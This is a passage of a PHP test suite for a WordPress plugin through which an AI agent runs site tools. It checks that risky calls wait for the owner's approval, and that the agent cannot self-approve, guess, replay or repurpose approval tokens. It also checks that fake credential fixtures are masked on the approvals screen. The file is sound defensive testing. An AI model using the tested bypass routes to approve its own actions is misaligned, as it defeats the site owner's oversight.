	$row = BT_MCP_Queue::get( $pid );
	eq( $row['status'] . '/' . $row['result'], 'failed/key_rotated', 'row failed: key_rotated' );
	eq( $row['args_enc'], '', 'undecryptable args wiped' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'nothing executed' );
	ok( null === BT_MCP_Queue::decrypt( 'not base64!' ) && null === BT_MCP_Queue::decrypt( base64_encode( 'short' ) ), 'garbage blobs decrypt to null' );

	// Cap 100.
	smart_reset();
	for ( $i = 0; $i < 100; $i++ ) {
		$p = park_password( 2, 'pw-' . $i );
		if ( ! is_wp_error( $p ) || 'bt_mcp_approval_pending' !== $p->get_error_code() ) {
			ok( false, 'park ' . $i . ' failed' );
		}
	}
	eq( BT_MCP_Queue::pending_count(), 100, '100 rows pending' );
	$p = park_password( 2, 'pw-100' );
	code( $p, 'bt_mcp_queue_full', '101st park refused' );
	eq( $p->get_error_data()['status'], 429, 'queue full is a 429' );
	ok( 0 === strpos( last_audit()['detail'], 'bt_mcp_queue_full' ) && 'denied' === last_audit()['result'], 'queue full audited denied' );
	eq( park_password( 2, 'pw-5' )->get_error_code(), 'bt_mcp_approval_pending', 'a duplicate still dedupes when full' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'a full queue never runs the call' );
	ok( false === strpos( json_encode( $GLOBALS['tables'] ), 'pw-42' ), '100 encrypted rows: no plaintext (F4)' );

	// Safe mode: 409 naming a queue row (D13), never a token. The owner
	// issues the one-time token on the approvals screen; the token path
	// closes the row.
	smart_reset();
	set_mode( 'safe' );
	$p = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Safe' ) );
	code( $p, 'bt_mcp_approval_required', 'safe: 409' );
	$sd = $p->get_error_data();
	eq( $sd['status'], 409, 'safe: 409 status' );
	eq( $sd['rule'], 'S0', 'safe: S0 rule' );
	ok( ! array_key_exists( 'approval_token', $sd ), 'safe: 409 carries no approval_token (agent cannot self-approve)' );
	ok( ! preg_match( '/[0-9a-f]{48}/', $p->get_error_message() . json_encode( $sd ) ), 'safe: no 48-hex token anywhere in the message or data' );
	ok( false === strpos( json_encode( $GLOBALS['options'] ), '"used"' ), 'safe: parking mints no token row' );
	ok( (bool) preg_match( '/^[0-9a-f]{16}$/', $sd['approval_id'] ), 'safe: queue approval_id' );
	eq( count( pending_rows() ), 1, 'safe: queue row written' );
	// The agent cannot mint a token: not as itself, not by guessing.
	$was = $GLOBALS['user_id'];
	$GLOBALS['user_id'] = 2;
	code( BT_MCP_Admin_Approvals::issue_token( $sd['approval_id'] ), 'bt_mcp_admin_only', 'safe: a non-owner cannot issue a token' );
	code( BT_MCP_Admin_Approvals::decide( 'token', $sd['approval_id'] ), 'bt_mcp_admin_only', 'safe: screen token decision is owner-only' );
	$GLOBALS['user_id'] = 0;
	code( BT_MCP_Admin_Approvals::issue_token( $sd['approval_id'] ), 'bt_mcp_admin_only', 'safe: logged out cannot issue a token' );
	$GLOBALS['user_id'] = $was;
	code( run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Safe', 'approval_token' => str_repeat( 'ab', 24 ) ) ), 'bt_mcp_approval_invalid', 'safe: guessed token refused' );
	eq( $GLOBALS['users'][2]->first_name, '', 'safe: nothing ran before the owner acted' );
	$tok = bt_mcp_test_owner_token( $sd['approval_id'] );
	ok( (bool) preg_match( '/^[0-9a-f]{48}$/', $tok ), 'safe: owner issues a 48-hex token on the screen' );
	ok( false === strpos( json_encode( $GLOBALS['options'] ), $tok ), 'safe: only the token hash is stored' );
	eq( last_audit()['tool_name'], 'bt-mcp/queue-token', 'safe: token issue audited' );
	ok( false === strpos( json_encode( last_audit() ), $tok ), 'safe: token not in the audit row' );
	code( run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Other', 'approval_token' => $tok ) ), 'bt_mcp_approval_invalid', 'safe: issued token bound to the args' );
	$ok = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Safe', 'approval_token' => $tok ) );
	noerr( $ok, 'safe: owner token repeat runs' );
	eq( $GLOBALS['users'][2]->first_name, 'Safe', 'safe: change applied' );
	eq( BT_MCP_Queue::get( $sd['approval_id'] )['status'], 'executed', 'safe: queue row closed by the token path' );
	eq( BT_MCP_Queue::get( $sd['approval_id'] )['args_enc'], '', 'safe: queue args wiped' );
	code( run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Safe', 'approval_token' => $tok ) ), 'bt_mcp_approval_used', 'safe: token single use' );
	$GLOBALS['user_id'] = BT_MCP_Capabilities::admin_user_id();
	code( BT_MCP_Admin_Approvals::issue_token( $sd['approval_id'] ), 'bt_mcp_approval_not_pending', 'safe: owner gets no token for a closed row' );
	$GLOBALS['user_id'] = $was;
	// The approvals screen source shows the token once from a transient, never in a URL.
	$scr = $GLOBALS['plugin_sources']['includes/admin/class-bt-mcp-admin-screen.php'] . $GLOBALS['plugin_sources']['includes/admin/class-bt-mcp-admin-approvals.php'];
	ok( ! preg_match( '/add_query_arg\([^;]*approval_token/', $scr ) && false !== strpos( $scr, 'delete_transient' ), 'screen: token shown once, never in the redirect URL' );

	// Queue unavailable: refuse (503), never run, never hand out a token.
	foreach ( array( 'smart', 'safe' ) as $qm ) {
		smart_reset();
		set_mode( $qm );
		update_option( 'bt_mcp_queue_disabled', '1' );
		$p = 'safe' === $qm ? run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Q' ) ) : park_password( 2, 'fallback' );
		code( $p, 'bt_mcp_approval_unavailable', $qm . ' no queue: refused, no token fallback' );
		eq( is_wp_error( $p ) ? $p->get_error_data()['status'] : 0, 503, $qm . ' no queue: 503' );
		ok( is_wp_error( $p ) && ! array_key_exists( 'approval_token', $p->get_error_data() ) && ! preg_match( '/[0-9a-f]{48}/', $p->get_error_message() ), $qm . ' no queue: no token in data or message' );
		eq( last_audit()['result'], 'denied', $qm . ' fallback audited denied' );
		ok( false !== strpos( last_audit()['detail'], 'queue=bt_mcp_queue_unavailable' ), $qm . ' fallback detail names the queue error' );
		eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', $qm . ' fallback never ran the call' );
		eq( $GLOBALS['users'][2]->first_name, '', $qm . ' fallback never ran the safe call' );
		eq( pending_rows(), array(), $qm . ' no queue row' );
		ok( empty( get_option( 'bt_mcp_approvals', array() ) ), $qm . ' no token row minted' );
	}

	// Digest.
	smart_reset();
	eq( BT_MCP_Queue::send_digest(), false, 'no digest when nothing is pending' );
	eq( $GLOBALS['mail'], array(), 'no mail sent' );
	park_password( 2, 'digest-pw' );
	run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ) );
	eq( BT_MCP_Queue::send_digest(), true, 'digest sent' );
	eq( count( $GLOBALS['mail'] ), 1, 'one mail' );
	$mail = $GLOBALS['mail'][0];
	eq( $mail['to'], 'brad@example.test', 'digest to the designated admin' );
	ok( false !== strpos( $mail['subject'], '2 call(s)' ), 'subject has the count' );
	ok( false !== strpos( $mail['body'], 'wp_update_user (rule B1' ) && false !== strpos( $mail['body'], 'wp_delete_user (rule A1' ), 'body lists tools and rules' );
	ok( false === stripos( $mail['body'], 'http' ) && false === strpos( $mail['body'], 'page=bt-mcp-approvals' ), 'body has no links' );
	ok( false === strpos( $mail['body'], 'digest-pw' ) && false === strpos( $mail['body'], 'reassign' ) && false === stripos( $mail['body'], 'approve' . '=' ), 'digest has no args and no approve link (D12)' );
	$next = BT_MCP_Queue::next_digest_time();
	ok( $next > time() && $next <= time() + 86400, 'next digest within 24 h' );
	eq( (int) gmdate( 'G', $next + (int) ( (float) get_option( 'gmt_offset' ) * 3600 ) ), 7, 'digest at 07:00 site time' );
	eq( (int) gmdate( 'i', $next ), 0, 'digest on the hour' );

	// Approvals screen core.
	$m = BT_MCP_Admin_Approvals::display_args( array( 'id' => 2, 'password' => 'x', 'nested' => array( 'api_key' => 'k', 'title' => 't' ) ) );
	eq( $m['password'], '••••', 'screen masks password' );
	eq( $m['nested']['api_key'], '••••', 'screen masks nested secrets' );
	eq( $m['nested']['title'], 't', 'screen keeps plain fields' );
	// Value-shape masking: secrets under innocent keys (snippet code, REST bodies).
	$shaped = array(
		'stripe in code'      => array( 'code' => "\$k = 'sk_live_51HxQabcdEFGH1234ijkl';", 'sk_live_51HxQabcdEFGH1234ijkl' ),
		'github token'        => array( 'body' => 'ghp_abcdefghijklmnopqrstuvwxyz0123456789', 'ghp_abcdefghijklmnopqrstuvwxyz0123456789' ),
		'aws key'             => array( 'code' => 'define( "AWS", "AKIAIOSFODNN7EXAMPLE" );', 'AKIAIOSFODNN7EXAMPLE' ),
		'google key'          => array( 'code' => "\$g = 'AIzaSyA1234567890abcdefghijklmnopqrs';", 'AIzaSyA1234567890abcdefghijklmnopqrs' ),
		'openai key'          => array( 'code' => '$o = "sk-proj-abcdefghij1234567890KLMN";', 'sk-proj-abcdefghij1234567890KLMN' ),
		'jwt'                 => array( 'value' => 'eyJhbGciOi.eyJzdWIiOiIx.SflKxwRJSMeKK', 'eyJhbGciOi.eyJzdWIiOiIx.SflKxwRJSMeKK' ),
		'bearer header'       => array( 'headers' => 'Authorization: Bearer abc123def456ghi789', 'abc123def456ghi789' ),
		'url credentials'     => array( 'url' => 'https://admin:hunter22@example.test/x', 'hunter22' ),
		'api_key literal'     => array( 'code' => "\$opts = array( 'api_key' => 'plainword' );", 'plainword' ),
		'define _KEY'         => array( 'code' => "define( 'MY_LICENSE_KEY', 'lic-123' );", 'lic-123' ),
		'password= query'     => array( 'path' => '/x?user=a&password=hunter2&y=1', 'hunter2' ),
		'json token'          => array( 'body' => '{"access_token": "tok_9f8e7d"}', 'tok_9f8e7d' ),
		'hex 40'              => array( 'code' => '$h = "da39a3ee5e6b4b0d3255bfef95601890afd80709";', 'da39a3ee5e6b4b0d3255bfef95601890afd80709' ),
		'base64 blob'         => array( 'code' => '$b = "Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MGFiY2RlZg==";', 'Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MGFiY2RlZg==' ),
		'wp hash'             => array( 'note' => '$P$Bhash2abcdefghijklmn', '$P$Bhash2abcdefghijklmn' ),
		'nested list'         => array( 'items' => array( array( 'x' => 'sk_test_abcdefgh12345' ) ), 'sk_test_abcdefgh12345' ),
		'object'              => array( 'obj' => (object) array( 'code' => 'ghp_ZYXWVUTSRQPONMLKJIHGFE0123456789' ), 'ghp_ZYXWVUTSRQPONMLKJIHGFE0123456789' ),
	);
	foreach ( $shaped as $label => $case ) {
		$secret = array_pop( $case );
		$out    = json_encode( BT_MCP_Admin_Approvals::display_args( $case ), JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE );
		ok( false === strpos( $out, $secret ) && false !== strpos( $out, '••••' ), 'screen masks by value shape: ' . $label );
	}
	$plain = array(
		'title'    => 'Hello world, a normal title',
		'code'     => 'add_filter( "the_title", function ( $t ) { return strtoupper( $t ); } );',
		'slug'     => 'my-very-long-post-slug-that-goes-on-and-on-for-a-while',
		'url'      => 'https://example.test/wp-content/uploads/2026/10/photo.jpg',
		'expected_code_sha256' => str_repeat( 'a1', 32 ),
		'password_reset_enabled' => 'yes',
		'content'  => 'The token economy and secret menu are words, not secrets.',
	);
	// Adversarial bypass shapes: CLIs, netrc, key blocks, non-prefixed secrets.
	$shaped2 = array(
		'curl user pass'   => array( 'cmd' => 'curl -s -u deploy:s3cr3t-key-9 https://api.test/d', 's3cr3t-key-9' ),
		'mysql password'   => array( 'cmd' => 'mysql -u root -pSup3rS3cret12 -h db < dump.sql', 'Sup3rS3cret12' ),
		'netrc password'   => array( 'netrc' => 'machine api.test login deploy password n3trc-s3cret-1', 'n3trc-s3cret-1' ),
		'aws secret'       => array( 'code' => '$s = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";', 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY' ),
		'psql url'         => array( 'url' => 'psql postgres://bob:hunt3r2-db@db:5432/app', 'hunt3r2-db' ),
		'lowercase token'  => array( 'note' => 'ref deadbeefdeadbeefdeadbeefdeadbeefdeadbeef', 'deadbeefdeadbeefdeadbeefdeadbeefdeadbeef' ),
		'private key'      => array( 'key' => "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA7bq3XyZ0123456789abcdef\n-----END RSA PRIVATE KEY-----", 'MIIEpAIBAAKCAQEA7bq3XyZ0123456789abcdef' ),
	);
	foreach ( $shaped2 as $label => $case ) {
		$secret = array_pop( $case );
		$out    = json_encode( BT_MCP_Admin_Approvals::display_args( $case ), JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE );
		ok( false === strpos( $out, $secret ) && false !== strpos( $out, '••••' ), 'screen masks bypass shape: ' . $label );
	}
	$shown = BT_MCP_Admin_Approvals::display_args( $plain );
	foreach ( $plain as $k => $v ) {
		if ( 'password_reset_enabled' === $k ) {
			continue;
		}
		eq( $shown[ $k ], $v, 'screen keeps plain value: ' . $k );
	}
	code( BT_MCP_Admin_Approvals::decide( 'bogus', 'x' ), 'bt_mcp_bad_args', 'unknown decision refused' );
	$ids = array_column( pending_rows(), 'approval_id' );
	eq( BT_MCP_Admin_Approvals::decide( 'reject', $ids[0] ), true, 'screen reject' );
	eq( BT_MCP_Admin_Approvals::decide( 'approve', $ids[1] )['status'], 'executed', 'screen approve' );
	eq( BT_MCP_Admin_Approvals::decide( 'sweep', '' ), array( 'pending' => 0 ), 'screen sweep' );

}


function test_plugin_activation_modes() {
	foreach ( array( 'safe' => 'S0', 'smart' => false, 'yolo' => false ) as $mode => $want ) {
		smart_reset();
		set_mode( $mode );
		$p = BT_MCP_Capabilities::parks( 'wp_activate_plugin', array( 'plugin' => 'hello-dolly/hello.php' ) );
		eq( false === $p ? false : $p['rule'], $want, $mode . ': turning on an installed plugin verdict' );
	}
	smart_reset();
	set_mode( 'safe' );
	$waited = run( 'wp_activate_plugin', array( 'plugin' => 'hello-dolly/hello.php' ) );
	ok( is_wp_error( $waited ) && 'S0' === ( $waited->get_error_data()['rule'] ?? '' ), 'Safe: turning on an installed plugin waits under S0' );
	foreach ( array( 'smart', 'yolo' ) as $mode ) {
		smart_reset();
		set_mode( $mode );
		$on = run( 'wp_activate_plugin', array( 'plugin' => 'hello-dolly/hello.php' ) );
		ok( is_array( $on ) && true === $on['activated'] && is_plugin_active( 'hello-dolly/hello.php' ), $mode . ': turning on an installed plugin runs' );
	}
}

function test_install_activate_approval() {
	smart_reset();
	$GLOBALS['wporg']['good-forms'] = array(
		'name' => 'Good Forms', 'slug' => 'good-forms', 'version' => '2.0',
		'requires' => '6.0', 'requires_php' => '7.4', 'tested' => '7.2',
		'active_installs' => 5000, 'last_updated' => '2026-12-01',
		'download_link' => 'https://downloads.wordpress.org/plugin/good-forms.2.0.zip',
	);
	$p = run( 'wp_install_plugin', array( 'slug' => 'good-forms', 'activate' => true, 'dry_run' => false ) );
	code( $p, 'bt_mcp_approval_pending', 'install with activate parks once' );
	eq( count( pending_rows() ), 1, 'only the install call is waiting' );
	$out = BT_MCP_Queue::approve( $p->get_error_data()['approval_id'] );
	eq( $out['status'], 'executed', 'one approval executes the install' );
	ok( is_plugin_active( 'good-forms/good-forms.php' ), 'install + activate ran with one approval' );
	$waiting = array_filter( pending_rows(), static function ( $row ) { return 'pending' === $row['status']; } );
	eq( count( $waiting ), 0, 'no second approval row for activation' );
	eq( count( pending_rows() ), 1, 'only the install row exists' );
}

function test_theme_install_registry() {
	smart_reset();
	$GLOBALS['themes'] = array(
		'blocksy' => array( 'exists' => true, 'name' => 'Blocksy', 'version' => '2.0.9', 'template' => 'blocksy' ),
	);
	$GLOBALS['wporg_themes'] = array(
		'parent-theme' => array(
			'name' => 'Parent Theme', 'slug' => 'parent-theme', 'version' => '2.0',
			'active_installs' => 100, 'last_updated' => '2026-12-01', 'requires' => '6.0', 'requires_php' => '7.4',
			'download_link' => 'https://downloads.wordpress.org/theme/parent-theme.2.0.zip',
		),
		'child-theme' => array(
			'name' => 'Child Theme', 'slug' => 'child-theme', 'version' => '1.0',
			'active_installs' => 10, 'last_updated' => '2026-12-01', 'requires' => '6.0', 'requires_php' => '7.4',
			'template' => 'parent-theme', 'parent' => array( 'slug' => 'parent-theme' ),
			'download_link' => 'https://downloads.wordpress.org/theme/child-theme.1.0.zip',
		),
	);
	update_option( 'stylesheet', 'blocksy' );
	update_option( 'template', 'blocksy' );
	set_mode( 'yolo' );
	$r = BT_MCP_Registry::execute_tool( array( 'name' => 'wp_install_theme', 'arguments' => array( 'slug' => 'child-theme', 'activate' => true, 'dry_run' => false ) ) );
	ok( is_array( $r ) && true === $r['installed'] && true === $r['active'], 'theme install via registry: child installed and active' );
	ok( ! empty( $r['undo_id'] ), 'theme install via registry: undo_id returned for the switch' );
	eq( get_stylesheet(), 'child-theme', 'theme install via registry: active theme is the child' );
	eq( get_template(), 'parent-theme', 'theme install via registry: parent theme is installed' );
	$row = ! empty( $r['undo_id'] ) ? BT_MCP_Undo::row( (int) $r['undo_id'] ) : null;
	$hint = $row ? json_decode( (string) $row['restore_hint'], true ) : null;
	ok( is_array( $hint ) && 'wp_switch_theme' === ( $hint['tool'] ?? '' ) && 'blocksy' === ( $hint['args']['stylesheet'] ?? '' ), 'theme install via registry: undo row points back to the old theme' );
	if ( is_array( $hint ) && isset( $hint['args'] ) ) {
		$back = run( $hint['tool'], $hint['args'] );
		ok( is_array( $back ) && 'blocksy' === get_stylesheet(), 'theme install via registry: replaying the undo hint returns to the old theme' );
	}
	ok( count( array_filter( $GLOBALS['themes_api_calls'], static function ( $s ) { return 'parent-theme' === $s; } ) ) >= 1, 'theme install via registry: parent link checked' );
}

/* ================================================================== */
/* 6a. queue races: conditional claims (Sentinel M1)                    */
/* ================================================================== */

function test_queue_race() {
	smart_reset();
	// approve() claims pending -> executing in one conditional UPDATE, so
	// two owners approving at once cannot both run the call: the database
	// serializes the guarded writes and only one affects a row.
	$GLOBALS['wpdb']->queries = array();
	$p   = park_password( 2, 'race-claim-pw' );
	$pid = $p->get_error_data()['approval_id'];
	noerr( BT_MCP_Queue::approve( $pid ), 'race: approve runs the parked call' );
	$claim = '';
	foreach ( $GLOBALS['wpdb']->queries as $q ) {
		if ( false !== strpos( $q, "SET status = 'executing'" ) && false !== strpos( $q, 'AND status' ) ) {
			$claim = $q;
		}
	}
	ok( false !== strpos( $claim, "status IN ('pending','stale')" ), 'race: approve claims with a conditional UPDATE' );
	$row = BT_MCP_Queue::get( $pid );
	eq( (int) $row['attempts'], 1, 'race: claim records the attempt' );
	eq( (int) $row['decided_by'], 1, 'race: claim records the decider' );
	ok( '' !== $row['decided_at'], 'race: claim records the decision time' );
	eq( $row['status'] . '/' . $row['args_enc'], 'executed/', 'race: approved call settles, args wiped' );

	// The guard holds: replaying the claim SQL touches nothing, so a loser
	// re-reads the row as settled instead of re-running the call.
	$rid = (int) $row['id'];
	$n   = $GLOBALS['wpdb']->query( "UPDATE wp_bt_mcp_pending SET status = 'executing' WHERE id = {$rid} AND status IN ('pending','stale')" );
	eq( $n, 0, 'race: a replayed claim affects no rows' );
	eq( (int) BT_MCP_Queue::get( $pid )['attempts'], 1, 'race: a replayed claim double-counts nothing' );
	code( BT_MCP_Queue::approve( $pid ), 'bt_mcp_approval_not_pending', 'race: an executed row cannot be approved again' );

	// The retry claim is conditional on failed + attempts + kept args.
	smart_reset();
	$GLOBALS['wpdb']->queries = array();
	$p   = run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ) );
	$pid = $p->get_error_data()['approval_id'];
	$GLOBALS['caps']['delete_users'] = false;
	BT_MCP_Queue::approve( $pid );
	BT_MCP_Queue::approve( $pid );
	$GLOBALS['caps']['delete_users'] = true;
	$retry_claim = '';
	foreach ( $GLOBALS['wpdb']->queries as $q ) {
		if ( false !== strpos( $q, "AND status = 'failed'" ) ) {
			$retry_claim = $q;
		}
	}
	ok( false !== strpos( $retry_claim, 'attempts = ' ) && false !== strpos( $retry_claim, "args_enc <> ''" ), 'race: retry claim guards on attempts and kept args' );

	// close_by_binding() closes pending/stale -> executed conditionally, so
	// two token uses racing each other cannot both run the call.
	smart_reset();
	set_mode( 'safe' );
	$GLOBALS['wpdb']->queries = array();
	$p   = run( 'wp_update_user', array( 'id' => 2, 'password' => 'race-close-pw' ) );
	$pid = $p->get_error_data()['approval_id'];
	$tok = bt_mcp_test_owner_token( $pid );
	noerr( run( 'wp_update_user', array( 'id' => 2, 'password' => 'race-close-pw', 'approval_token' => $tok ) ), 'race: token path runs the parked call' );
	$close = '';
	foreach ( $GLOBALS['wpdb']->queries as $q ) {
		if ( false !== strpos( $q, "SET status = 'executed'" ) ) {
			$close = $q;
		}
	}
	ok( false !== strpos( $close, "AND status IN ('pending','stale')" ), 'race: token close is a conditional UPDATE' );
	$row = BT_MCP_Queue::get( $pid );
	eq( $row['status'] . '/' . $row['args_enc'], 'executed/', 'race: token close settles the row, args wiped' );
	eq( (int) $row['decided_by'], 1, 'race: token close records the decider' );
	$rid = (int) $row['id'];
	$n   = $GLOBALS['wpdb']->query( "UPDATE wp_bt_mcp_pending SET status = 'executed', args_enc = '' WHERE id = {$rid} AND status IN ('pending','stale')" );
	eq( $n, 0, 'race: a replayed token close affects no rows' );

	// The stale path is conditional too: a moved target marks stale once.
	smart_reset();
	set_mode( 'safe' );
	$GLOBALS['wpdb']->queries = array();
	$p   = run( 'wp_update_user', array( 'id' => 2, 'password' => 'race-stale-pw' ) );
	$pid = $p->get_error_data()['approval_id'];
	$tok = bt_mcp_test_owner_token( $pid );
	$GLOBALS['user_meta'][2]['first_name'] = array( 'Moved at 9am' );
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'race-stale-pw', 'approval_token' => $tok ) ), 'bt_mcp_approval_stale', 'race: moved target goes stale' );
	$mark = '';
	foreach ( $GLOBALS['wpdb']->queries as $q ) {
		if ( false !== strpos( $q, "SET status = 'stale'" ) ) {
			$mark = $q;
		}
	}
	ok( false !== strpos( $mark, "AND status IN ('pending','stale')" ), 'race: stale marking is a conditional UPDATE' );
}

/* ================================================================== */
/* 6b. token attacks: binding, expiry, race, burn, stale target        */
/* ================================================================== */

function test_token_attacks() {
	smart_reset();
	// Parking mints no token and stores no approval row.
	$p  = park_password( 2, 'tok-pw' );
	$sd = $p->get_error_data();
	ok( ! array_key_exists( 'approval_token', $sd ), 'token attacks: park mints no token' );
	ok( empty( get_option( 'bt_mcp_approvals', array() ) ), 'token attacks: parking stores no token row' );

	// Wrong user, tampered args, guessed and malformed tokens: all refused.
	$tok = bt_mcp_test_owner_token( $sd['approval_id'] );
	ok( (bool) preg_match( '/^[0-9a-f]{48}$/', $tok ), 'token attacks: owner token shape' );
	$GLOBALS['user_id'] = 2;
	code( BT_MCP_Capabilities::check_approval( 'wp_update_user', array( 'id' => 2, 'password' => 'tok-pw', 'approval_token' => $tok ) ), 'bt_mcp_approval_invalid', 'token attacks: wrong user refused' );
	$GLOBALS['user_id'] = 1;
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'other-pw', 'approval_token' => $tok ) ), 'bt_mcp_approval_invalid', 'token attacks: tampered args refused' );
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'tok-pw', 'approval_token' => str_repeat( 'zz', 24 ) ) ), 'bt_mcp_approval_invalid', 'token attacks: non-hex junk refused' );
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'tok-pw', 'approval_token' => 'short' ) ), 'bt_mcp_approval_invalid', 'token attacks: short junk refused' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'token attacks: refused calls changed nothing' );

	// Tool substitution is refused at the check (same args, another tool).
	$other = BT_MCP_Capabilities::issue_approval( 1, 'wp_update_user', array( 'id' => 2, 'first_name' => 'T' ) );
	$other = is_array( $other ) ? $other['approval_token'] : '';
	code( BT_MCP_Capabilities::check_approval( 'wp_delete_user', array( 'id' => 2, 'first_name' => 'T', 'approval_token' => $other ) ), 'bt_mcp_approval_invalid', 'token attacks: token bound to the tool' );

	// Expiry: a fresh, unused token past its time is refused as expired.
	smart_reset();
	$p   = park_password( 2, 'exp-pw' );
	$tok = bt_mcp_test_owner_token( $p->get_error_data()['approval_id'] );
	$rows = get_option( 'bt_mcp_approvals', array() );
	foreach ( $rows as $i => $row ) {
		$rows[ $i ]['expires'] = time() - 5;
	}
	update_option( 'bt_mcp_approvals', $rows );
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'exp-pw', 'approval_token' => $tok ) ), 'bt_mcp_approval_expired', 'token attacks: expired token refused' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'token attacks: expired token changed nothing' );

	// Race: replaying a stale blob (used=0 restored) still loses to the claim.
	smart_reset();
	$p    = park_password( 2, 'race-pw' );
	$tok  = bt_mcp_test_owner_token( $p->get_error_data()['approval_id'] );
	$blob = get_option( 'bt_mcp_approvals', array() );
	noerr( run( 'wp_update_user', array( 'id' => 2, 'password' => 'race-pw', 'approval_token' => $tok ) ), 'token attacks: first use runs' );
	update_option( 'bt_mcp_approvals', $blob );
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'race-pw', 'approval_token' => $tok ) ), 'bt_mcp_approval_used', 'token attacks: stale-blob replay blocked by the claim' );

	// A crashed call burns its token: the retry is refused, a fresh token runs.
	smart_reset();
	$p   = park_password( 2, 'burn-pw' );
	$tok = bt_mcp_test_owner_token( $p->get_error_data()['approval_id'] );
	$GLOBALS['throw_in_update_user'] = true;
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'burn-pw', 'approval_token' => $tok ) ), 'bt_mcp_handler_exception', 'token attacks: crash surfaces' );
	$GLOBALS['throw_in_update_user'] = false;
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'burn-pw', 'approval_token' => $tok ) ), 'bt_mcp_approval_invalid', 'token attacks: burned token cannot be replayed' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'token attacks: crash changed nothing' );
	$tok2 = bt_mcp_test_owner_token( run( 'wp_update_user', array( 'id' => 2, 'password' => 'burn-pw' ) ) );
	noerr( run( 'wp_update_user', array( 'id' => 2, 'password' => 'burn-pw', 'approval_token' => $tok2 ) ), 'token attacks: fresh owner token runs the retry' );

	// Stale target: neither the screen nor the token path skips confirmation.
	// (The move is a user_meta change, the proven before_sha signal.)
	smart_reset();
	$p   = park_password( 2, 'stale-pw' );
	$aid = $p->get_error_data()['approval_id'];
	$GLOBALS['user_meta'][2]['first_name'] = array( 'Changed at 8am' );
	code( BT_MCP_Admin_Approvals::issue_token( $aid ), 'bt_mcp_approval_stale', 'token attacks: screen issues no token for a moved target' );
	eq( BT_MCP_Queue::get( $aid )['status'], 'stale', 'token attacks: moved row marked stale' );
	smart_reset();
	$p   = park_password( 2, 'stale2-pw' );
	$tok = bt_mcp_test_owner_token( $p->get_error_data()['approval_id'] );
	$GLOBALS['user_meta'][2]['first_name'] = array( 'Changed at 8am' );
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'stale2-pw', 'approval_token' => $tok ) ), 'bt_mcp_approval_stale', 'token attacks: token path refuses a moved target' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'token attacks: stale run changed nothing further' );
	code( run( 'wp_update_user', array( 'id' => 2, 'password' => 'stale2-pw', 'approval_token' => $tok ) ), 'bt_mcp_approval_used', 'token attacks: stale token stays consumed' );
}

/* ================================================================== */
/* 7. no self-approval                                                 */
/* ================================================================== */

function test_no_self_approve() {
	$allowed = array( 'includes/class-bt-mcp-queue.php', 'includes/admin/class-bt-mcp-admin-approvals.php' );
	$checked = 0;
	foreach ( $GLOBALS['plugin_sources'] as $rel => $src ) {
		if ( in_array( $rel, $allowed, true ) ) {
			continue;
		}
		++$checked;
		// Token minting (issue_approval) lives in capabilities and is called
		// only from the approvals screen.
		$mint = 'includes/class-bt-mcp-capabilities.php' === $rel ? '' : '|issue_approval';
		if ( preg_match( '/BT_MCP_Queue::(approve|reject|reject_expired)\s*\(|BT_MCP_Admin_Approvals::(decide|issue_token)|execute_approved' . $mint . '/', $src, $hit ) ) {
			ok( false, $rel . ' references ' . $hit[0] );
		}
		if ( preg_match( '/bt_mcp_pending/', $src ) && ! in_array( $rel, array( 'uninstall.php', 'includes/class-bt-mcp-lifecycle.php', 'includes/tools/class-bt-mcp-handlers-snapshots-write.php' ), true ) ) {
			ok( false, $rel . ' touches the pending table directly' );
		}
	}
	ok( $checked > 50, 'scanned ' . $checked . ' plugin files' );
	// The registry reaches the queue only through park / read / close paths
	// (never an approval or a note).
	$reg = $GLOBALS['plugin_sources']['includes/class-bt-mcp-registry.php'];
	preg_match_all( '/BT_MCP_Queue::(\w+)/', $reg, $m );
	$calls = array_values( array_unique( $m[1] ) );
	sort( $calls );
	eq( $calls, array( 'approval_fresh', 'approved_open', 'available', 'binding', 'close_by_binding', 'executing', 'finish_open', 'note', 'park', 'pending_rule', 'settle_emails_for_binding' ), 'registry queue calls are park/read/close/note only' );
	// finish_open is only reachable for a row the owner already approved.
	ok( false !== strpos( $reg, "\$open && \$open['rule'] === \$park['rule']" ), 'finish_open only follows an owner-approved open row' );
	// Handler map: no tool maps to the queue or approvals file.
	foreach ( BT_MCP_Registry::handler_map() as $tool => $file ) {
		ok( false === strpos( $file, 'queue' ) && false === strpos( $file, 'approvals' ), $tool . ' handler file is not the queue' );
	}
	// can_decide refuses every non-human path: logged out, wrong user, no cap.
	smart_reset();
	$GLOBALS['user_id'] = 0;
	code( BT_MCP_Queue::can_decide(), 'bt_mcp_admin_only', 'logged out cannot decide' );
	$GLOBALS['user_id'] = 2;
	code( BT_MCP_Queue::can_decide(), 'bt_mcp_admin_only', 'other admin cannot decide' );
	$GLOBALS['user_id'] = 1;
